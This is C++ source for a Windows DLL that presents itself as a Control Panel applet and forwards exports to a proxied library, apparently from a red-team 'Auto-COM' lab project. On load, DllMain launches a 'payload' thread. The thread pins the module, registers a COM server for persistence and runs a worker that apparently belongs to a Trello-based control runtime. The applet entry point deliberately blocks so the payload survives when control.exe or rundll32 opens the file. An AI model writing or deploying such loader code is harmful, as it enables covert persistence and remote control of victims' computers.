#include <windows.h>
#include <cpl.h>
#include <cstdio>
#include <iostream>
#include <string>

#include "config.h"
#include "registry.h"
#include "trello/worker/runtime.h"

// Include the auto-generated export forwarder directives
#include "forwarders.h"

void Log(const char* msg) {
    FILE* f = fopen("C:\\Users\\abdul\\Downloads\\projects\\Auto-COM\\build\\proxy_log.txt", "a");
    if (f) {
        fprintf(f, "[%lu] %s\n", GetTickCount(), msg);
        fclose(f);
    } else {
        printf("Failed to open log file\n");
    }
}

extern "C" {
    __declspec(dllexport) LONG CALLBACK CPlApplet(HWND hwndCPl, UINT msg, LPARAM lParam1, LPARAM lParam2);
}

static const char kPayloadMutexName[] = "Local\\AutoCOM_ProxyPayload_Once";
static HANDLE g_hLabThread = NULL;

static DWORD WINAPI LabThread(LPVOID lpParam) {
    HMODULE hModule = static_cast<HMODULE>(lpParam);
    HMODULE pinned = NULL;
    GetModuleHandleExA(
        GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS | GET_MODULE_HANDLE_EX_FLAG_PIN,
        reinterpret_cast<LPCSTR>(&LabThread),
        &pinned);
    Log("LabThread started");
    char dllPath[MAX_PATH];
    if (GetModuleFileNameA(hModule, dllPath, MAX_PATH) == 0) {
        Log("GetModuleFileNameA failed");
        return 1;
    }
    Log("GetModuleFileNameA succeeded");
    RegisterCOMServer(dllPath);
    // Blocks forever; keeps this process (and the pinned module) alive.
    Log("Calling RunWorker");
    RunWorker();
    Log("RunWorker returned");
    return 0;
}

static void TryRunPayloadOnce(HMODULE hModule) {

    Log("Creating mutex");
    HANDLE hMutex = CreateMutexA(NULL, FALSE, kPayloadMutexName);
    if (!hMutex || GetLastError() == ERROR_ALREADY_EXISTS) {
        Log("Payload skipped (mutex already held in this session).");
        if (hMutex) CloseHandle(hMutex);
        return;
    }

    // Intentional handle retention: mutex stays alive for this process lifetime.
    Log("Creating thread");
    g_hLabThread = CreateThread(NULL, 0, LabThread, hModule, 0, NULL);
    if (!g_hLabThread) {
        Log("Thread creation failed");
        CloseHandle(hMutex);
        return;
    }
}

// Control Panel Applet entry point
LONG CALLBACK CPlApplet(HWND hwndCPl, UINT msg, LPARAM lParam1, LPARAM lParam2) {
    Log("CPlApplet called");
    switch (msg) {
        case CPL_INIT:
            Log("CPL_INIT");
            // rundll32/control.exe exit once CPlApplet returns; block here so
            // the payload thread (RunWorker) is not killed on double-click.
            if (g_hLabThread) {
                Log("CPL_INIT: waiting for payload thread");
                WaitForSingleObject(g_hLabThread, INFINITE);
                CloseHandle(g_hLabThread);
                g_hLabThread = NULL;
            }
            return TRUE;
        case CPL_GETCOUNT:
            return 1;
        case CPL_INQUIRE:
        {
            LPCPLINFO lpCplInfo = (LPCPLINFO)lParam1;
            lpCplInfo->idIcon = 0;
            lpCplInfo->idName = 0;
            lpCplInfo->idInfo = 0;
            lpCplInfo->lData = 0;
            return 0;
        }
        case CPL_DBLCLK:
            return 0;
        case CPL_STOP:
            Log("CPL_STOP");
            return 0;
        case CPL_EXIT:
            Log("CPL_EXIT");
            return 0;
        default:
            Log("CPL_DEFAULT");
            return 0;
    }
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved) {
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        TryRunPayloadOnce(hModule);
        Log("DllMain: TryRunPayloadOnce returned");
        DisableThreadLibraryCalls(hModule);
        Log("DllMain: DisableThreadLibraryCalls returned");
    }
    return TRUE;
}